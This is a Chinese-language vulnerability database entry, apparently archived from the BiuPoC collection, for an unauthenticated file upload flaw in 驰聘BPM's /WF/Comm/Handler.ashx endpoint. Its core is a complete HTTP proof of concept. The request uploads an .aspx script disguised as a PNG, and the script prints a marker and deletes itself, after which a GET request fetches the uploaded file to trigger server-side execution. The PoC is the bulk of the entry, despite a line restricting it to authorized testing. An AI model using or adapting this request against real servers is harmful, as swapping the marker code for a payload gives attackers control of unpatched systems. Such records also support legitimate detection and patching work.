---
title: 驰聘BPM /WF/Comm/Handler.ashx 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传,HW-2023
vendor: ''
product: 驰聘BPM
published: '2025-07-19'
poc: Public
language: http
source: https://gobysec.net/updates#Chipin
biupoc_url: https://poc.biu.life/ti/Lsjuu3g58GAtKJGn2HWQZ6rqH-PIGt7Kt1qRn15Er_9fJnE7-IjjA0wetXqFMle_HhdUa884ztOJthi3b49ur95AxEdugnRdqkcGjbk
references:
- https://nosec.org/m/share/5900.html
- https://github.com/Nriver/wy876-POC/blob/main/%E9%A9%B0%E9%AA%8BBPM/%E9%A9%B0%E9%AA%8BBPM%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 驰聘BPM /WF/Comm/Handler.ashx 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Lsjuu3g58GAtKJGn2HWQZ6rqH-PIGt7Kt1qRn15Er_9fJnE7-IjjA0wetXqFMle_HhdUa884ztOJthi3b49ur95AxEdugnRdqkcGjbk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传,HW-2023
- **影响产品**：驰聘BPM
- **收录日期**：2025-07-19
- **PoC 状态**：Public

## 描述

驰聘BPM /WF/Comm/Handler.ashx 存在未授权文件上传漏洞，攻击者可利用该漏洞获取服务器控制权限。

## PoC

```http
POST /WF/Comm/Handler.ashx?DoType=HttpHandler&DoMethod=RichUploadFile&HttpHandlerName=BP.WF.HttpHandler.WF_Comm_Sys&Directory=Mazi HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Length: 367
Content-Type: multipart/form-data; boundary=b2237e8d2568d8ea2d2d05cb81dfa346

--b2237e8d2568d8ea2d2d05cb81dfa346
Content-Disposition: form-data; name="edit"; filename="5e4abc9e0d.aspx"
Content-Type: image/png

<% 
        Response.Write("56bc58c67eb59a4f50078753100e7f69")
        CreateObject("Scripting.FileSystemObject").DeleteFile(server.mappath(Request.ServerVariables("SCRIPT_NAME")))
        %>
--b2237e8d2568d8ea2d2d05cb81dfa346--

GET /DataUser/RichTextFile/Mazi/5e4abc9e0d.aspx HTTP/1.1
```

独立文件：[`pocs/2025/2025_驰聘bpm-wf-comm-handler-ashx-文件上传漏洞.http`](../../pocs/2025/2025_驰聘bpm-wf-comm-handler-ashx-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Chipin
- https://nosec.org/m/share/5900.html
- https://github.com/Nriver/wy876-POC/blob/main/%E9%A9%B0%E9%AA%8BBPM/%E9%A9%B0%E9%AA%8BBPM%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
